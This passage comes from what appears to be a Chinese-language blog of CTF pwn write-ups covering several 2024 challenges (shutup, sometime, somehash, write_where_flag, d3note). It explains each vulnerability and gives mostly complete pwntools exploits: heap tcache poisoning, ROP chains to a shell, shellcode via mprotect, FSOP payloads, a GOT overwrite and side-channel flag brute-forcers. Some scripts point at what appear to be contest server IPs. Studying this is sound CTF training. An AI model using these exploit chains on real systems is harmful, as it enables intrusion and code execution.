sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=1

def run():
	if(local):
		return process(elf_path)
	return remote('3.75.185.198',2000)

p=run()

def menu(c):
	sla(b'> ',tbs(c))

def create(x,y,w,h,content):
	menu(1)
	sla(b'x: ',tbs(x))
	sla(b'y: ',tbs(y))
	sla(b'width: ',tbs(w))
	sla(b'height: ',tbs(h))
	sla(b'color(1=red, 2=green): ',tbs(1))
	sa(b'content: ',content)

def delete(x,y):
	menu(2)
	sla(b'x: ',tbs(x))
	sla(b'y: ',tbs(y))

def select(x,y):
	menu(3)
	sla(b'x: ',tbs(x))
	sla(b'y: ',tbs(y))

def edit(content):
	menu(4)
	sla(b'New content: ',content)

def show():
	menu(5)
	ru(b'Box content:\n')

create(0,0,8,1,b'a')

select(0,0)
delete(0,0)
#dbg()
show()

heap_base=u64(r(6).ljust(8,b'\x00'))<<12
leak('heap',heap_base)

for i in range(1,10):
	create(0,i,8,0x10,b'a')

select(0,8)

for i in range(1,9):
	delete(0,i)

show()
libc_base=u64(r(6).ljust(8,b'\x00'))-0x219CE0
leak('libc',libc_base)

for i in range(1,8):
	create(0,i,8,0x10,b'a')

create(2,0,4,0x10,b'a')
create(1,0,3,0x10,b'a')
create(1,1,3,0x10,b'a')
create(1,2,1,0x8,b'a')

select(1,1)

delete(1,0)
delete(1,1)

environ=libc_base+libc.sym['__environ']

edit(p64((heap_base+0xa90)^(heap_base>>12)))

create(1,0,3,0x10,b'a')

create(1,1,4,0x10,b'a')#申请不同大小,以免管理节点chunk内容被程序清空,不过其实相同也没什么影响

note=flat({0x0:3,
0x8:3,
0x10:heap_base,
0x18:8,
0x20:1,
0x28:environ},filler=b'\x00')
edit(note)
select(1,1)
show()
stack=u64(r(8))

leak('stack',stack)
select(1,0)
note=flat({0x0:3,
0x8:3,
0x10:heap_base,
0x18:8,
0x20:6,
0x28:stack-0x120},filler=b'\x00')
edit(note)
select(1,1)
pop_rdi_ret=libc_base+0x2a3e5
system=libc.sym['system']
#dbg()
edit(p64(pop_rdi_ret)+p64(stack-0x120+0x20)+p64(libc_base+0x29139)+p64(libc_base+system)+b'/bin/sh\x00')
menu(6)
irt()
```

# 2024长城杯-shutup

**标签:无回显|rop|shellcode|gadget发现**

tmd,有思路都写了三个小时,太菜了 orz

主函数

```c
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  setv();
  read(0, &unk_601380, 0x40uLL);
  read_in();
  return 0LL;
}
```

往bss读取了64个字节

read_in()

```c
__int64 read_in()
{
  int v0; // eax
  char nptr[16]; // [rsp+0h] [rbp-10h] BYREF

  while ( read(0, nptr, 0x10uLL) > 0 )
  {
    v0 = atoi(nptr);
    read(0, nptr, v0);
    qword_601060[0] += atoi(nptr);
  }
  return qword_601060[0];
}
```

读取当读取的字节为零(套接字断开)的时候就能结束循环

**看到这种没有输出的题目,第一时间就要想到利用已有的libc指针构造syscall**

然后mprotect修改权限执行shellcode

且注意到`qword_601060[0] += atoi(nptr);`明显可以用来调整read指针为syscall

此外恰好题目给了一个这样的函数

```c
__int64 __fastcall sub_4006B7(int a1)
{
  return qword_601060[a1];
}
```

如果rdi为负数,那么就可以取出read的指针,后面还可以用来置rax系统调用号

---

先理清一下流程

开始题目允许我们写入64个字节,暂时不知道有什么用,先略过

```c
read(0, &unk_601380, 0x40uLL);
```

之后进入到read_in函数,其允许我们自定义读取的字节数,也就是说我们能够布置近乎任意长的ropchain

但是只能一次,因为该循环的结束条件是关闭写管道,之后再调用read就无效了

第一思路是先栈溢出返回到`sub_4006B7`利用负数取出got表上的read指针

取出后,注意到`+=atoi`的对象是`qword_6011060`,恰好再跳转`0x400715`就能将rax存入该处

但此时因为结尾的`leave;ret`,所以这里需要准备一次栈迁移

这里就体现出开头读取64字节的作用了,其可以用于栈迁移

并且再往下,我们需要跳转到`0x4006FC`进行指针调整,rbp是可控的,所以我们可以寻找一个地方放置对应的字符串,其也是可以放在`0x601380`

之后又有一次栈迁移同理处理

```
.text:00000000004006D2                               ; __unwind {
.text:00000000004006D2 55                            push    rbp
.text:00000000004006D3 48 89 E5                      mov     rbp, rsp
.text:00000000004006D6 48 83 EC 10                   sub     rsp, 10h
.text:00000000004006DA EB 40                         jmp     short loc_40071C
.text:00000000004006DA
.text:00000000004006DC                               ; ---------------------------------------------------------------------------
.text:00000000004006DC
.text:00000000004006DC                               loc_4006DC:                             ; CODE XREF: read_in+63↓j
.text:00000000004006DC 48 8D 45 F0                   lea     rax, [rbp+nptr]
.text:00000000004006E0 48 89 C7                      mov     rdi, rax                        ; nptr
.text:00000000004006E3 E8 68 FE FF FF                call    atoi
.text:00000000004006E3
.text:00000000004006E8 48 63 D0                      movsxd  rdx, eax                        ; nbytes
.text:00000000004006EB 48 8D 45 F0                   lea     rax, [rbp+nptr]
.text:00000000004006EF 48 89 C6                      mov     rsi, rax                        ; buf
.text:00000000004006F2 BF 00 00 00 00                mov     edi, 0                          ; fd
.text:00000000004006F7 E8 34 FE FF FF                call    read
.text:00000000004006F7
.text:00000000004006FC 48 8D 45 F0                   lea     rax, [rbp+nptr]
.text:0000000000400700 48 89 C7                      mov     rdi, rax                        ; nptr
.text:0000000000400703 E8 48 FE FF FF                call    atoi
.text:0000000000400703
.text:0000000000400708 48 63 D0                      movsxd  rdx, eax
.text:000000000040070B 48 8B 05 4E 09 20 00          mov     rax, cs:qword_601060
.text:0000000000400712 48 01 D0                      add     rax, rdx
.text:0000000000400715 48 89 05 44 09 20 00          mov     cs:qword_601060, rax
.text:0000000000400715
.text:000000000040071C
.text:000000000040071C                               loc_40071C:                             ; CODE XREF: read_in+8↑j
.text:000000000040071C 48 8D 45 F0                   lea     rax, [rbp+nptr]
.text:0000000000400720 BA 10 00 00 00                mov     edx, 10h                        ; nbytes
.text:0000000000400725 48 89 C6                      mov     rsi, rax                        ; buf
.text:0000000000400728 BF 00 00 00 00                mov     edi, 0                          ; fd
.text:000000000040072D E8 FE FD FF FF                call    read
.text:000000000040072D
.text:0000000000400732 48 85 C0                      test    rax, rax
.text:0000000000400735 7F A5                         jg      short loc_4006DC
.text:0000000000400735
.text:0000000000400737 48 8B 05 22 09 20 00          mov     rax, cs:qword_601060
.text:000000000040073E C9                            leave
.text:000000000040073F C3                            retn
.text:000000000040073F                               ; } // starts at 4006D2
.text:000000000040073F
.text:000000000040073F                               read_in endp
```

现在我们已经在`0x601060`放置了一个`syscall;ret`gadget的地址了

之后利用csu就能进行调用了,但现在面临的一个问题是开头读取的64个字节太短了,既要布置栈迁移rop流

又要布置字符串,剩余的空间完全不可能允许我们布置csu以及shellcode

好在天无绝人之路

注意看

```
.text:00000000004006B7                               var_4= dword ptr -4
.text:00000000004006B7
.text:00000000004006B7                               ; __unwind {
.text:00000000004006B7 55                            push    rbp
.text:00000000004006B8 48 89 E5                      mov     rbp, rsp
.text:00000000004006BB 89 7D FC                      mov     [rbp+var_4], edi
.text:00000000004006BE 8B 45 FC                      mov     eax, [rbp+var_4]
.text:00000000004006C1 48 98                         cdqe
.text:00000000004006C3 48 C1 E0 03                   shl     rax, 3
.text:00000000004006C7 48 05 60 10 60 00             add     rax, 601060h
.text:00000000004006CD 48 8B 00                      mov     rax, [rax]
.text:00000000004006D0 5D                            pop     rbp
.text:00000000004006D1 C3                            retn
.text:00000000004006D1                               ; } // starts at 4006B7
```

从`0x4006BB`处,不是就有一个将`edi`放到`[rbp+var_4]`处

而elf中是存在`pop rdi;ret`和`pop_rbp;ret`这两个gadget的,那岂不就是说可以通过布置rop流来在bss段上任意写!!!

不过考虑到之后会利用`edi`作为下表偏移从`0x601060`处取值,如果edi太大那么就可能会读到空洞中,从而导致段错误

还好mov指令是不要求操作数对齐的,因此我们可以每次写入一个字节就rbp+1,以此写入多次来完成布置

```py
def more(addr,shellcode):
	payload=b''
	for i in range(len(shellcode)):
		if shellcode[i]==0:
			addr+=1
			continue
		if i !=0:
			payload+=p64(addr)
		payload+=p64(pop_rdi_ret)+p64(shellcode[i])
		payload+=p64(0x4006BB)
		addr+=1
	return payload
```

开头的64字节放不下的ropchain和shellcode就可以利用这个放置

到此思路就明朗了

只需要解决最后一个问题,如果布置系统调用号??题目中是没有可用的gadget的

其实上面已经提过一嘴了

我们可以在开始读取64字节的时候,就写入一个10(mprotect系统调用号)在内存中,之后再通过`sub_4006B7`取出放置到rax中,最后通过csu调用mprotect并返回到shellcode处getflag

```py
from pwn import*

elf_path='./shutup'

libc=ELF('./libc-2.23.so',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=1

def run():
	if(local):
		return process(elf_path)
	return remote('127.0.0.1',1234)

def more(addr,shellcode):
	payload=b''
	for i in range(len(shellcode)):
		if shellcode[i]==0:
			addr+=1
			continue
		if i !=0:
			payload+=p64(addr)
		payload+=p64(pop_rdi_ret)+p64(shellcode[i])
		payload+=p64(0x4006BB)
		addr+=1
	return payload

sys_ret=0xbc375
read=0xf7250
offset=sys_ret-read
pop_rdi_ret=0x4007e3
pop_rbp_ret=0x4005c0
leave_ret=0x40073E
p=run()

payload1=p64(0x6013b0)+p64(0x4006FC)
payload1+=p64(0x4006b7)+p64(10)
payload1+=tbs(offset)
payload1+=b'\0'*9
payload1+=p64(0x6013b8)+p64(leave_ret)

s(payload1)

sleep(1)

s(b'8000')
rop_chain=p64(0x4007DA)+p64(0)+p64(1)+p64(0x601390)+p64(0)+p64(0)+p64(103)+p64(0x4007C0)+p64(0)*2+p64(1)+p64(0x601060)+p64(7)+p64(0x1000)+p64(0x601000)+p64(0x4007C0)+p64(0)*7+p64(0x601600)

shellcode=shellcraft.open('flag')
shellcode+=shellcraft.read(3,0x601800,32)
shellcode+=shellcraft.write(1,0x601800,32)
shellcode=asm(shellcode)

payload2=b'a'*16+p64(0x6013c4)
payload2+=more(0x6013c4,rop_chain)+p64(0x601604)
payload2+=more(0x601604,shellcode)+p64(0x601380)
payload2+=p64(pop_rdi_ret)+p64(0xFFFFFFEF)+p64(0x4006B7)+p64(0x400715)
s(payload2)

#dbg()
p.shutdown('write')

irt()
```

# 2024长城杯-sometime

**标签:堆重叠|FSOP**

靠,犯蠢有点严重

```c
*(_BYTE *)now = 0;
```

一直没注意到强转成byte指针了,以为是整个置零,导致完全不知道有什么用

题目保护是全开的,都是现在glibc堆题常规了

提供了add,show,delete三个功能

```c
int show()
{
  int result; // eax

  result = (int)now;
  if ( now )
    return printf("%s", *(const char **)now);
  return result;
}

void *add()
{
  void *result; // rax
  unsigned int nbytes; // [rsp+4h] [rbp-Ch]
  void *nbytes_4; // [rsp+8h] [rbp-8h]

  now = malloc(8uLL);
  printf("size> ");
  result = (void *)getint();
  nbytes = (unsigned int)result;
  if ( (unsigned int)result <= 0x100 )
  {
    nbytes_4 = malloc((int)result);
    printf("note> ");
    read(0, nbytes_4, nbytes);
    result = now;
    *(_QWORD *)now = nbytes_4;
  }
  return result;
}

void delete()
{
  if ( now )
  {
    free(*(void **)now);
    free(now);
    now = 0LL;
  }
}
```

限制了申请chunk的大小,且对chunk的操作仅限于刚申请出来时的初始化

乍一看没有漏洞点,但是函数在开始时注册了一个watch函数

```c
signal(14, watch);

void watch()
{
  if ( op )
  {
    if ( op == 1 )
    {
      evil_behave("(The system will self-destruct in 1 seconds.)", 1000000LL);
      evil_behave("(The system will self-destruct in 0 seconds.)", 0LL);
      exit(0);
    }
  }
  else
  {
    some_say("success! I arrive that.", 1000000LL);
    evil_say("Who is there!", 500000LL);
    some_say("Damn! He found us. Hury up!", 1000000LL);
    evil_say("!!!!!!", 2000000LL);
    evil_say(
      "Do you honestly believe pulling off something this amateurish will get you a shell? It's downright laughable.",
      500000LL);
    evil_behave("(The system will self-destruct in 20 seconds.)", 1000000LL);
    some_say("I can only assist up to this point. Sorry.", 100000LL);
    alarm(0x14u);
    *(_BYTE *)now = 0;
  }
  ++op;
}
```

第一次时间到的时候会有一次将now的最低字节改为0

这有什么用??毕竟我们又不能利用now指针写,只能拿去释放

但我们知道free时的绝大部分检查都是基于`size`域的,若我们伪造一个位于tcache范围外的size,并通过各种检查

那么释放的时候,岂不是就能获得一个unsorted chunk,再利用切割特性就能泄露libc

当然伪造的时候需要注意,free的指针指向一个`0x100`对齐的区域,所以size需要布置在上一个`0xf8`处

到此为止,我们已经能够获得libcbase与heapbase,准备工作已经就绪

现在思路很明确,任意写修改vtable完成fsop利用

至于任意写思路很清晰,劫持tcache,这也是本题一大难点,因为对chunk的操作限制极大,同一种大小的chunk几乎只能申请一个,当然不释放的情况下能有多个,但不释放之后却也完全无法对这个chunk进行任何操作

但之前我们利用unsorted完成了一个堆块堆叠,我们可以申请一个较大的堆块A堆叠两个较小的堆块BC

其中大小满足A>B+C&&B!=C,我自己选择的是`0x110,0x40,0x50`

然后B,C是位于tcache链中的,考虑到tcache取出时对size几乎没有任何检查

我们第一次申请A写B和C的size为`0x101`,然后申请B和C出来,并在申请完成后立即释放此时BC会被放置到`0x100`链

再一次申请A并写C的next为stderr的地址,最后两次申请出stderr,完成house of apple利用

**exp:**

```py
from pwn import*

elf_path='./sometime'

libc=ELF('./libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=1

def run():
	if(local):
		return process(elf_path)
	return remote('127.0.0.1',1234)

p=run()

def menu(cho):
	sla(b'(1:add,2:release,3:print)> ',tbs(cho))

def add(size,content):
	menu(1)
	sla(b'size> ',tbs(size))
	sa(b'note> ',content)

def show():
	menu(3)

def delete():
	menu(2)

add(0x40,b'\0'*0x38+p64(0x421))
add(0x30,b'a')
delete()
add(0x40,b'b')
delete()
add(0x60,b'c')
delete()
add(0xe0,b'd')
delete()
add(0xd0,b'e')
delete()
add(0xc0,b'f')
delete()
add(0xb0,b'\0'*0x48+p64(0x21)+b'\0'*0x18+p64(0x21))

add(0x60,b'c')
sla(b'I can only assist up to this point. Sorry.\n',b'2')

add(0x100,b'g'*8)

show()
ru(b'g'*8)
libc.address=u64(r(6).ljust(8,b'\x00'))-0x21a0d0
leak('libc',libc.address)
delete()

add(0x100,b'g'*0x10)

show()
ru(b'g'*0x10)
heap_base=u64(r(6).ljust(8,b'\x00'))-0x2f0
leak('heap',heap_base)
stderr=libc.sym['_IO_2_1_stderr_']
delete()
add(0x100,b'a'*0x28+p64(0x101)+b'a'*0x38+p64(0x101))
delete()
add(0x30,b'a')
delete()

add(0x40,b'a')
delete()
add(0x100,b'a'*0x28+p64(0x101)+b'a'*0x38+p64(0x101)+p64((stderr)^(heap_base>>12)))
add(0xf0,b'a')

payload=flat(
{
0x00:b'  sh\0',
0xd8:libc.address+0x2160c0,
0xa0:stderr-0x10,
0x8:0,
0x20:0,
0xd0:stderr-0x10,
0x58:libc.sym['system'],
0x28:1,
0x30:0
},
filler=b'\x00',
length=0xe0)
add(0xf0,payload)
#dbg()
irt()
```

**2024长城杯-somehash**

**标签:负数溢出|格式化字符串漏洞**

这题的漏洞点在于没有对负数进行检查

```c
v10 = getint("name length> ");
if ( v10 > 256 )
  _exit(0);
printf("name> ");
buf[v10] = read(0, buf, (unsigned __int16)v10);
```

导致可以在bss上buf往前任意写一个字节,但这有什么用呢

我们可以知道这题是partial relro,并且可以发现

```c
read(0, buf, 0x100uLL);
sub_2476((unsigned int)dword_5078);
v6 = strlen(buf);
```

那么有没有可能在strlen解析之前,修改其got表为printf的got表,毕竟二者刚好只有一个字节之差,而且任意写一字节漏洞刚好位于strlen之前

并且，printf的返回值是输出字符的数量，strlen也是字符数量，并不影响后续程序的逻辑

另外这题别被hash表的计算干扰了,其和解题基本没有关系

```py
from pwn import*

elf_path='./somehash'

libc=ELF('./libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=1

def run():
	if(local):
		return process(elf_path)
	return remote('127.0.0.1',1234)

p=run()

sla(b'name length> ',b'-152')
dbg()
sa(b'name> ',b'a'*0x80)
#.......
#剩下的都是格式化字符串老生常谈的东西了,就不写了
irt()
```

# 2024d3ctf-write_where_flag

**标签:侧信道**

比较有意思的一道侧信道题目,赛后wp看到了四种解法,但总的算起来其实是三种办法

先分析下题目,附件中给出了源码,以及dockfile(可以自己起一个,把libc拖出来)

其每次会将libc的代码段映射部分信息打印给我们

```c
FILE* maps_stream = fopen("/proc/self/maps", "r");

  int count = 1;
  char *line = NULL;
  uint64_t len = 0;
  uint64_t addr_start = 0, addr_end = 0, offset = 0, major_id = 0, minor_id = 0, inode_id = 0;
  char mode[0x10], file_path[0x100];
  memset(mode, 0, sizeof(mode));
  memset(file_path, 0, sizeof(file_path));

  while (getline(&line, &len, maps_stream) != -1 ) {
    sscanf(line,"%lx-%lx%s%lx%lu:%lu%lu%s",
      &addr_start, &addr_end, mode, &offset,
      &major_id, &minor_id, &inode_id, file_path
    );
    if (count == 10) {
      libc_code_addr_start = addr_start;
      libc_code_addr_end = addr_end;
      break;
    }
    count++;
  }
```

第10次就好刚好是libc的代码段

之后无限次的允许我们使用flag中的一个字节(未知)去覆盖该段的任意一个字节

```c
  while (scanf("%lu%u", &addr, &offset) == 2) {
    if (!(libc_code_addr_start <= addr && addr < libc_code_addr_end) ||
        !(offset >= FLAG_PREFIX_LENGTH && offset < strlen(flag) - FLAG_SUFFIX_LENGTH))
      break;

    write_mem(addr, flag[offset]);
  }

void write_mem(uint64_t addr, uint8_t byte) {
  int fd = open("/proc/self/mem", O_RDWR);
  lseek(fd, addr, SEEK_SET);
  write(fd, &byte, 1);
  close(fd);
}
```

其中`/proc/self/mem`文件允许我们无视映射时的权限对内存进行修改

## solution1

第一种解法这也是比赛时我自己的思路,但可惜没能做出来,因为一些libc中的点没找到

这种思路是利用已知的libc中的机器码中刚好对应ascii字符的,只要我们能够找到`a-f0-9`所有对应的机器码,这样我们随机将flag中的一个字节覆盖此处时

如果与原先不同,那么程序就会崩溃,以此来判断flag

但这个思路最麻烦的就是:因为要运行到此处,就几乎只能从scanf函数中寻找,而就算scnaf中找到了,程序也不一定会运行到此处,甚至运行到了也不一定会崩溃

这就是这种思路的最大限制,不能方便的找到可用的ascii覆盖目标

最终没能做出来,但赛后看到一篇wp也是这个思路,但是其做出来了

[‌⁢⁡⁢‍⁡‬⁤‬‬﻿⁢⁤⁤‍‍﻿⁤⁡‌⁤⁣‬﻿⁤⁢⁢⁣‍⁢‬‬‌﻿‍‬‌⁣2024 04.26 d3ctf wp - LaoGong - 飞书云文档 (feishu.cn)](https://ycznkvrmzo.feishu.cn/docx/LKTtdcWYIov9k1xCawgcGY0knFf)如下:

![](./images/05.webp)

```py
...
to = 2.5
def test(addr, offset):
    addr -= 0x26000
    # p = remote("host", port)
    libc.address = int((b"0x" + p.recvuntil(b"-", drop=True)).decode(), base=16)
    p.recvuntil(b"}\n")
    # info("libc.address = 0x%x", libc.address)
    # p.sendline((str(addr + libc.address) + " " + str(offset + 6)).encode())
    try:
        p.sendline((str(addr + libc.address) + " " + str(offset + 6)).encode())
        p.recv(1, timeout=to)
        p.sendline((str(addr + libc.address) + " " + str(offset + 6)).encode())
        p.recv(1, timeout=to)
    except EOFError:
        print("crash")
        return 0
    finally:
        # p.interactive()
        p.close()
    print("nocrash")
    return 1

flag = ""
for i in range(41):
    s = "0123456789abcdef"
    res_set = set(s)
    for addr in addrs:
        if test(addr, i):
            res_set &= set(addrs[addr])
        else:
            res_set -= set(addrs[addr])
        if len(res_set) == 1:
            flag += res_set.pop()
            break
        elif len(res_set) == 0:
            assert False
    else:
        print(res_set)
        assert False
    print(flag)

# {0411134c0ddfd04f1a109efc672f54a0053fb206}
```

可以看出来,其并不是直接找到所有ascii对应的机器码

有些位置只用于确认一个集合,这倒是没想到

## solution2

第二种思路确实没想到,有两个解法都是这种思路,简单来说就是修改报错字符串寻址,根据报错字符串的偏移进行侧信道攻击

个人觉得是比较好的一种思路,选择其中一种举例

在stack_chk_fail中会进行字符串打印

```
.text:0000000000136720 F3 0F 1E FA                   endbr64
.text:0000000000136724 50                            push    rax
.text:0000000000136725 58                            pop     rax
.text:0000000000136726 48 8D 3D FE 51 0A 00          lea     rdi, aStackSmashingD            ; "stack smashing detected"
.text:000000000013672D 48 83 EC 08                   sub     rsp, 8
.text:0000000000136731 E8 0A 00 00 00                call    __fortify_fail
.text:0000000000136731                               ; } // starts at 136720
```

若我们修改其lea的偏移,就会输出不同的字符串以此来判别flag

问题在于如何进入stack_chk_fail

在scanf中是这样检测的

```
.text:0000000000060CEF 48 8B 54 24 18                mov     rdx, [rsp+0D8h+var_C0]
.text:0000000000060CF4 64 48 2B 14 25 28 00 00 00    sub     rdx, fs:28h
.text:0000000000060CFD 75 08                         jnz     short loc_60D07
.text:0000000000060CFD
.text:0000000000060CFF 48 81 C4 D8 00 00 00          add     rsp, 0D8h
.text:0000000000060D06 C3                            retn
.text:0000000000060D06
.text:0000000000060D07                               ; ---------------------------------------------------------------------------
.text:0000000000060D07
.text:0000000000060D07                               loc_60D07:                              ; CODE XREF: scanf+BD↑j
.text:0000000000060D07 E8 14 5A 0D 00                call    __stack_chk_fail
```

虽然我们无法改变canary,但是如果在取出时,我们覆盖一个字节可以使得取出错误的canary,那么就一定会触发stack_chk_fail

就像这样

```
.text:0000000000060CEF 48 8B 54 24 32                mov     rdx, [rsp+0D8h+var_A8+2]
```

exp:

```py
from pwn import *
# context.terminal = ["zellij", "action", "new-pane", "-d", "down", "-c", "--", "zsh", "-c"]
context.update(arch='amd64', os='linux')
context.log_level = 'info'
exe_path = ('./vuln')
exe = context.binary = ELF(exe_path)
libc = ELF('libc.so.6')

host = '47.103.122.127'
port = 30217

# host = "127.0.0.1"
# port = 9999

# if sys.argv[1] == 'r':
#     p = remote(host, port)
# elif sys.argv[1] == 'p':
#     p = process(exe_path)
# else:
#     p = gdb.debug(exe_path, 'b *$rebase(0x170c)')

def one_gadget(filename, base_addr=0):
  return [(int(i, p)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

def gdb_pause(p):
    gdb.attach(p)
    pause()

def pwn(idx, p):
    libc.address = int(b"0x"+(p.recv(12)), 16)-0x26000

    # print(hex(libc.address+0x5c57d))

    p.sendlineafter(b"}}", str(libc.address+0x138f39)+" "+str(idx))
    # p.sendlineafter(b"}}", str(libc.address+0x137c92)+" "+str(5))

    p.sendline(str(libc.address+0x5c57d)+" "+str(8))

    p.sendline(str(libc.address+0x5c57d)+" "+str(8))
    return p.recvall()[5:]

# f = open("./turn", "w")

flag = "d3ctf{"

for i in range(0, 60):
    p = remote(host, port)

    try:
        res = pwn(i, p)[0:3]
        if res == b"ktr":
            flag += "a"
        elif res == b"tra":
            flag += "b"
        elif res == b"rac":
            flag += "c"
        elif res == b"ace":
            flag += "d"
        elif res == b"ces":
            flag += "e"
        elif res == b"esy":
            flag += "f"
        elif res == b"ed ":
            flag += "1"
        elif res == b"d s":
            flag += "2"
        elif res == b" st":
            flag += "3"
        elif res == b"sta":
            flag += "4"
        elif res == b"tac":
            flag += "5"
        elif res == b"ack":
            flag += "6"
        elif res == b"ck ":
            flag += "7"
        elif res == b"k f":
            flag += "8"
        elif res == b" fr":
            flag += "9"
        elif res == b"zed":
            flag += "0"
            continue
        # f.write(str(i))
        # f.write(res.decode())
        # f.write("\n")
    except EOFError:
        continue
# f.close()
flag+= "}"
print(flag)
print(len(flag))
```

另外一种大差不差,只不过是用vtable报错,但更不好想

[D^3CTF WP (qq.com)](https://mp.weixin.qq.com/s?__biz=Mzg5OTUzNDY2Nw==&mid=2247484107&idx=1&sn=46d493e9685702515b514325db8ebca0&chksm=c05098eff72711f979f1db15f2c22017383f8f3f5078b65c7ede96be75b11720a1a0cf3d401f&mpshare=1&scene=23&srcid=0429KRSmkPyt4kmBPl5s657E&sharer_shareinfo=cf93709293538b1626fda061b971ff8d&sharer_shareinfo_first=cf93709293538b1626fda061b971ff8d#rd)

[D^3CTF 2024 By W&M - W&M Team (wm-team.cn)](https://blog.wm-team.cn/index.php/archives/75/#Write+flag+where)

## solution3

解法3也就是官方给出的解法

查看scanf源代码，可以看到以下代码：

```c
......

        case L_('u'):        /* Unsigned decimal integer.  */
          base = 10;
          goto number;

        case L_('d'):        /* Signed decimal integer.  */
          base = 10;
          flags |= NUMBER_SIGNED;
          goto number;

        case L_('i'):        /* Generic number.  */
          base = 0;
          flags |= NUMBER_SIGNED;

        number:
          c = inchar ();
          if (__glibc_unlikely (c == EOF))
            input_error ();

          /* Check for a sign.  */
          if (c == L_('-') || c == L_('+'))
            {
              char_buffer_add (&charbuf, c);
              if (width > 0)
                --width;
              c = inchar ();
            }

......
```

即输入数字时，会先判断符号，所以可以将`+`修改为某个标志符，根据下次输入的程序的运行来判断爆破是否正确。对应反汇编为

```
.text:0000000000068BFA 83 E8 2B                      sub     eax, 2Bh ; '+'
.text:0000000000068BFD 49 8D 57 01                   lea     rdx, [r15+1]
.text:0000000000068C01 83 E0 FD                      and     eax, 0FFFFFFFDh
.text:0000000000068C04 75 63                         jnz     short loc_68C69
```

然后只需将sub eax,2Bh中的2B改为对应的标志符即可

但是修改后，仍然无法判断，可以对比修改前的程序和修改后的程序同时运行，发现_strtoull_internal函数运行前后返回值不同，发现修改函数中符号判断位置

```
.text:0000000000054686 C7 44 24 1C 00 00 00 00       mov     [rsp+58h+var_3C], 0
.text:000000000005468E 41 80 FF 2B                   cmp     r15b, 2Bh ; '+'
.text:0000000000054692 0F 84 78 01 00 00             jz      loc_54810
```

修改完这两个位置后，就可以对接下来的输入进行判断了

1.如果猜测标志字符是字母，请输入 ?1 代表 %lu，如果 ?是对应的字符，则等待%u的输入，如果没有则直接退出。

2.如果您猜测标志字符是数字，请输入？对于 %lu，如果 ?是对应的数字，则直接退出，如果不是，则等待%u。

exp:

```py
#!/usr/bin/env python3
from pwn import*
#context.log_level = 'debug'

io = remote('0.0.0.0', 10001)
#io = process("./vuln")
io.recvuntil(b'd3ctf{[a-f0-9]{')
n = int(io.recv(2))
io.close()

def guess(c, offset):
    global io
    #io = process('./vuln')
    io = remote('0.0.0.0',10001)

    #attach(io, 'b write_mem')
    #pause()

    code_base = int(io.recvuntil(b'-', True), 16)
    io.recvuntil(b'}}\n')

    loc = 0x68bfa + 2 - 0x26000 + code_base
    io.sendline(str(loc).encode())
    io.sendline(str(offset).encode())

    loc = 0x5468e + 3 - 0x26000 + code_base
    io.sendline(str(loc).encode())
    io.sendline(str(offset).encode())

    if c in nums:
        io.sendline(c.encode())
    else:
        io.sendline(c.encode()+b'1')

s = "abcdef"
nums = "1234567890"
flag = "d3ctf{"

sign = 0
for i in range(6, 6+n):
    sign = 0
    for c in s:
        guess(c, i)
        try:
            io.recv(timeout=0.2)
            flag += c
            sign = 1
            io.close()
            break
        except:
            io.close()
            continue
    if sign:
        continue
    for c in nums:
        guess(c, i)
        try:
            io.recv(timeout=0.2)
            io.close()
            continue
        except:
            flag += c
            io.close()
            break

    print(flag)

flag = flag + "}"
print(flag)
```

个人认为官方这个解法反而不太好想到了

# 2024d3ctf-d3note

**标签:负数溢出**

负数溢出,然后虚拟内存空间中存在一块存放了一些介质信息的rw内存块

其他没啥好说的,直接改got表就是了

```py
from pwn import*

elf_path='./pwn'

libc=ELF('./libc.so.6',checksec=False)

elf=ELF(elf_path,checksec=False)

context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
	if(script):
		gdb.attach(p, script)
	else:
		gdb.attach(p)
		pause()

local=0
